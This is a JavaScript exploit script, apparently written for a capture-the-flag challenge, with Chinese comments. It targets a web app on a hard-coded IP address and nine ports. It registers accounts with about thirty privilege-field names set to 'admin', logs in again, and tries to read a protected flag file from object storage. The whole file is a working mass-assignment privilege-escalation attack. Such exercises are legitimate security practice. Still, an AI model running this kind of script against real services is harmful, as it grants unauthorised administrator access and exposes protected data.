// probe56: 关键假设 —— register 时带的 role 字段被写入用户记录，
// 而 register 返回的会话快照是 guest；但 login 会从记录里读 role。
// 因此必须「register(role=admin) -> login -> /api/me & /cos」。
const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32056, 32062, 32071, 32088, 32097];
const P = 'Passw0rd!';

const j = async (port, path, opt = {}) => {
  const r = await fetch(`http://${HOST}:${port}${path}`, opt);
  const t = await r.text();
  let d; try { d = JSON.parse(t); } catch { d = t; }
  return { status: r.status, data: d, sid: (r.headers.get('set-cookie') || '').match(/sid=([0-9a-f]+)/)?.[1], raw: t };
};
const reg = (port, body) => j(port, '/api/register', { method: 'POST', headers: { 'content-type': 'application/json' }, body });
const login = (port, body) => j(port, '/api/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body });
const me = (port, sid) => j(port, '/api/me', { headers: { cookie: 'sid=' + sid } });
const cos = (port, sid) => j(port, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: 'sid=' + sid } });

const FIELDS = ['role', 'Role', 'ROLE', 'is_admin', 'isAdmin', 'isadmin', 'admin', 'type', 'level',
  'privilege', 'privileges', 'group', 'groups', 'rank', 'power', 'user_type', 'account_type',
  'scope', 'role_name', 'roles', 'permissions', 'permission', 'auth', 'authority', 'status',
  'verified', 'trust', 'vip', 'superuser', 'flags'];

(async () => {
  let found = null;
  for (const port of PORTS) {
    console.log(`\n=== ${port}`);
    for (const f of FIELDS) {
      const u = 'r' + Math.random().toString(36).slice(2, 9);
      const body = JSON.stringify({ username: u, password: P, [f]: 'admin' });
      const r1 = await reg(port, body);
      if (r1.status !== 200) { console.log(`   ${f}: reg ${r1.status}`); continue; }
      const m1 = await me(port, r1.sid);
      // 关键：用 login 重新建会话
      const r2 = await login(port, JSON.stringify({ username: u, password: P }));
      const m2 = await me(port, r2.sid);
      const c2 = await cos(port, r2.sid);
      const flag = (m1.data && m1.data.role) + '/' + (m2.data && m2.data.role);
      const mark = (flag !== 'guest/guest' || c2.status === 200) ? '  <<<< HIT' : '';
      console.log(`   ${f}: reg-me=${JSON.stringify(m1.data)} login-me=${JSON.stringify(m2.data)} cos=${c2.status}:${c2.raw.length}${mark}`);
      if (c2.status === 200) { console.log('   FLAGPART2 =', c2.raw); found = port; }
    }
  }
  if (!found) console.log('\nno hit');
})();
